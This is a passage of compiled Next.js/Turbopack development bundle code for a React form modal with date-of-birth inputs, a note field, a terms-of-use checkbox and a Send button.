                                            lineNumber: 369,
                                            columnNumber: 37
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 355,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("b", {
                                        className: "text-[#9a979e] text-[14px] mb-[7px] block",
                                        children: t('Date of Birth')
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 374,
                                        columnNumber: 33
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 373,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "grid grid-cols-3 gap-[10px]",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                    className: `input w-full border ${errors.dateOfBirthDay ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] px-[11px] rounded-[10px] bg-white text-[16px] mb-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200`,
                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                                        type: "number",
                                                        name: "dateOfBirthDay",
                                                        value: formData.dateOfBirthDay,
                                                        onChange: handleInputChange,
                                                        min: "1",
                                                        max: (()=>{
                                                            const monthNum = parseInt(formData.dateOfBirthMonth);
                                                            const yearNum = parseInt(formData.dateOfBirthYear);
                                                            if (!isNaN(monthNum) && monthNum >= 1 && monthNum <= 12 && !isNaN(yearNum)) {
                                                                return getMaxDaysInMonth(monthNum, yearNum);
                                                            }
                                                            return 31; // Default max
                                                        })(),
                                                        maxLength: 2,
                                                        inputMode: "numeric",
                                                        placeholder: t('Day'),
                                                        className: "w-full outline-0 h-full"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 379,
                                                        columnNumber: 29
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 378,
                                                    columnNumber: 37
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                errors.dateOfBirthDay && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                                    className: "text-red-500 text-[14px] mt-[-5px] mb-[10px]",
                                                    children: errors.dateOfBirthDay
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 400,
                                                    columnNumber: 41
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                            lineNumber: 377,
                                            columnNumber: 33
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                    className: `input w-full border ${errors.dateOfBirthMonth ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] px-[11px] rounded-[10px] bg-white text-[16px] mb-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200`,
                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                                        type: "number",
                                                        name: "dateOfBirthMonth",
                                                        value: formData.dateOfBirthMonth,
                                                        onChange: handleInputChange,
                                                        min: "1",
                                                        max: "12",
                                                        maxLength: 2,
                                                        inputMode: "numeric",
                                                        placeholder: t('Month'),
                                                        className: "w-full outline-0 h-full"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 405,
                                                        columnNumber: 29
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 404,
                                                    columnNumber: 37
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                errors.dateOfBirthMonth && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                                    className: "text-red-500 text-[14px] mt-[-5px] mb-[10px]",
                                                    children: errors.dateOfBirthMonth
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 419,
                                                    columnNumber: 41
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                            lineNumber: 403,
                                            columnNumber: 33
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            children: [
                                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                    className: `input w-full border ${errors.dateOfBirthYear ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] px-[11px] rounded-[10px] bg-white text-[16px] mb-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200`,
                                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                                        type: "number",
                                                        name: "dateOfBirthYear",
                                                        value: formData.dateOfBirthYear,
                                                        onChange: handleInputChange,
                                                        min: "1900",
                                                        maxLength: 4,
                                                        inputMode: "numeric",
                                                        placeholder: t('Year'),
                                                        className: "w-full outline-0 h-full"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 424,
                                                        columnNumber: 29
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 423,
                                                    columnNumber: 37
                                                }, ("TURBOPACK compile-time value", void 0)),
                                                errors.dateOfBirthYear && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                                    className: "text-red-500 text-[14px] mt-[-5px] mb-[10px]",
                                                    children: errors.dateOfBirthYear
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 437,
                                                    columnNumber: 41
                                                }, ("TURBOPACK compile-time value", void 0))
                                            ]
                                        }, void 0, true, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                            lineNumber: 422,
                                            columnNumber: 33
                                        }, ("TURBOPACK compile-time value", void 0))
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 376,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "input w-full border border-[#d4dbe3] h-[100px] px-[11px] py-[11px] rounded-[10px] bg-white text-[16px] mb-[10px]",
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("textarea", {
                                        name: "note",
                                        value: formData.note,
                                        onChange: handleInputChange,
                                        className: "w-full outline-0 h-full resize-none",
                                        placeholder: t('Note')
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 443,
                                        columnNumber: 25
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 442,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                        className: "text-[#9a979e] text-[14px] mb-[7px]",
                                        children: t('Our response will be sent to you within 14 - 48 hours.')
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 453,
                                        columnNumber: 33
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 452,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "mt-[15px] mb-[20px]",
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                        className: "cursor-pointer flex items-center gap-[5px] text-[14px]",
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("label", {
                                                className: "inline-flex items-center cursor-pointer",
                                                children: [
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                                        type: "checkbox",
                                                        className: "sr-only",
                                                        checked: agreedToTerms,
                                                        onChange: (e)=>setAgreedToTerms(e.target.checked)
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 459,
                                                        columnNumber: 41
                                                    }, ("TURBOPACK compile-time value", void 0)),
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                        className: `w-[16px] h-[16px] rounded-[4px] flex items-center justify-center border transition-all duration-200 ${agreedToTerms ? 'bg-blue-600 border-blue-600' : 'bg-white border-gray-300'}`,
                                                        children: agreedToTerms && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                                            className: "w-[12px] h-[12px] text-white",
                                                            fill: "none",
                                                            stroke: "currentColor",
                                                            strokeWidth: "3",
                                                            viewBox: "0 0 24 24",
                                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                                                strokeLinecap: "round",
                                                                strokeLinejoin: "round",
                                                                d: "M5 13l4 4L19 7"
                                                            }, void 0, false, {
                                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                                lineNumber: 468,
                                                                columnNumber: 53
                                                            }, ("TURBOPACK compile-time value", void 0))
                                                        }, void 0, false, {
                                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                            lineNumber: 467,
                                                            columnNumber: 49
                                                        }, ("TURBOPACK compile-time value", void 0))
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 465,
                                                        columnNumber: 41
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                ]
                                            }, void 0, true, {
                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                lineNumber: 458,
                                                columnNumber: 37
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            capitalizeFirst(t('I agree with')),
                                            ' ',
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("a", {
                                                href: "#",
                                                className: "text-[#0d6efd] flex items-center gap-[5px] inline",
                                                onClick: (e)=>e.preventDefault(),
                                                children: [
                                                    t('Terms of use'),
                                                    " ",
                                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$react$2d$fontawesome$2f$dist$2f$index$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["FontAwesomeIcon"], {
                                                        icon: __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$free$2d$solid$2d$svg$2d$icons$2f$faExternalLink$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["faExternalLink"],
                                                        size: "xs"
                                                    }, void 0, false, {
                                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                        lineNumber: 479,
                                                        columnNumber: 61
                                                    }, ("TURBOPACK compile-time value", void 0))
                                                ]
                                            }, void 0, true, {
                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                lineNumber: 474,
                                                columnNumber: 33
                                            }, ("TURBOPACK compile-time value", void 0))
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 457,
                                        columnNumber: 33
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 456,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    className: "w-full mt-[20px]",
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                                        type: "submit",
                                        disabled: isLoading,
                                        className: `w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-[40px] pt-[10px] pb-[10px] flex items-center justify-center cursor-pointer transition-colors hover:bg-[#0052b3] ${isLoading ? 'cursor-not-allowed opacity-80' : ''}`,
                                        children: isLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            className: "h-5 w-5 animate-spin rounded-full border-2 border-white border-b-transparent border-l-transparent"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                            lineNumber: 491,
                                            columnNumber: 33
                                        }, ("TURBOPACK compile-time value", void 0)) : t('Send')
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 485,
                                        columnNumber: 25
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                    lineNumber: 484,
                                    columnNumber: 29
                                }, ("TURBOPACK compile-time value", void 0))
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                            lineNumber: 325,
                            columnNumber: 25
                        }, ("TURBOPACK compile-time value", void 0))
                    }, void 0, false, {
                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                        lineNumber: 324,
                        columnNumber: 21
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                    lineNumber: 323,
                    columnNumber: 17
                }, ("TURBOPACK compile-time value", void 0))
            ]
        }, void 0, true, {
            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
            lineNumber: 310,
            columnNumber: 13
        }, ("TURBOPACK compile-time value", void 0))
    }, void 0, false, {
        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
        lineNumber: 309,
        columnNumber: 9
    }, ("TURBOPACK compile-time value", void 0));
};
const __TURBOPACK__default__export__ = InitModal;
}),
];

//# sourceMappingURL=Documents_fiel%20s%E1%BB%ADa%201%20%282%29_src_cced228e._.js.map